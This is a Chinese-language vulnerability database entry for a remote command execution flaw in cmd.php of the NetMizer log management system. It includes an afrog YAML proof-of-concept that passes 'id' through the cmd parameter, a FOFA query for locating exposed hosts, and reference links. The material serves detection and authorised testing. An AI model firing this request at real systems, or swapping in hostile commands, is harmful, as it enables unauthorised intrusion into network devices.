---
title: 'netmizer-log-management-cmd-php-rce: NetMizer 日志管理系统 cmd.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NetMizer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netmizer-log-management-cmd-php-rce.yaml
biupoc_url: https://poc.biu.life/ti/Q8NHwjv5ahYwN9EpoFiL411F43QwWj7KtgrJbgSEkri3wr-UiieqHZvkh3_t1FkOrohwdsnwYS5jL7jJhQE8sglVwUHDOTLDro4PxgXm1Cox3NgTvrDq-z6YpnSpTVHWxvVEQ-AQeur2ZvniCYKjBjPEJJxi2hPhTQ
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/NetMizer%20%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20cmd.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/data-manage-cmd-rce.html
- https://blog.csdn.net/2301_81383433/article/details/146515867
- https://sxksec.cn/2025/05/08/lou-dong-zhi-shi-ku/netmizer-ri-zhi-guan-li-xi-tong-cmd-cun-zai-ming-ling-zhi-lou-dong/
- https://www.ddpoc.com/DVB-2022-3541.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/NetMizer/NetMizer%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fhostipreport%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8RCE%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/netmizer-manage-connect-start-ifname-rce.html
- https://peiqi.wgpsec.org/wiki/iot/NetMizer/NetMizer%20%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20main.html%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.html
- https://www.cnblogs.com/Byp0ss403/p/18815150
- https://mrxn.net/jswz/netmizer-search-qq-start-rce.html
- https://mrxn.net/jswz/netmizer-search-search-appname-rce.html
- https://cn-sec.com/archives/3972780.html
- https://mrxn.net/jswz/netmizer-search-troubleip-appname-rce.html
---

# netmizer-log-management-cmd-php-rce: NetMizer 日志管理系统 cmd.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q8NHwjv5ahYwN9EpoFiL411F43QwWj7KtgrJbgSEkri3wr-UiieqHZvkh3_t1FkOrohwdsnwYS5jL7jJhQE8sglVwUHDOTLDro4PxgXm1Cox3NgTvrDq-z6YpnSpTVHWxvVEQ-AQeur2ZvniCYKjBjPEJJxi2hPhTQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NetMizer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NetMizer 日志管理系统 cmd.php中存在远程命令执行漏洞，攻击者通过传入 cmd参数即可命令执行fofa: title="NetMizer 日志管理系统"

## PoC

```yaml
id: netmizer-log-management-cmd-php-rce

info:
  name: NetMizer 日志管理系统 cmd.php 远程命令执行漏洞
  author: zan8in
  severity: critical
  description: |-
    NetMizer 日志管理系统 cmd.php中存在远程命令执行漏洞，攻击者通过传入 cmd参数即可命令执行
    fofa: title="NetMizer 日志管理系统"
  tags: netmizer,rce
  created: 2025/03/19

rules:
  r0:
    request:
      method: GET
      path: /data/manage/cmd.php?cmd=id
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_netmizer-log-management-cmd-php-rce-netmizer-日志管理系统-cmd-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_netmizer-log-management-cmd-php-rce-netmizer-日志管理系统-cmd-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netmizer-log-management-cmd-php-rce.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/NetMizer%20%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20cmd.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/data-manage-cmd-rce.html
- https://blog.csdn.net/2301_81383433/article/details/146515867
- https://sxksec.cn/2025/05/08/lou-dong-zhi-shi-ku/netmizer-ri-zhi-guan-li-xi-tong-cmd-cun-zai-ming-ling-zhi-lou-dong/
- https://www.ddpoc.com/DVB-2022-3541.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/NetMizer/NetMizer%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fhostipreport%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8RCE%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/netmizer-manage-connect-start-ifname-rce.html
- https://peiqi.wgpsec.org/wiki/iot/NetMizer/NetMizer%20%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20main.html%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.html
- https://www.cnblogs.com/Byp0ss403/p/18815150
- https://mrxn.net/jswz/netmizer-search-qq-start-rce.html
- https://mrxn.net/jswz/netmizer-search-search-appname-rce.html
- https://cn-sec.com/archives/3972780.html
- https://mrxn.net/jswz/netmizer-search-troubleip-appname-rce.html
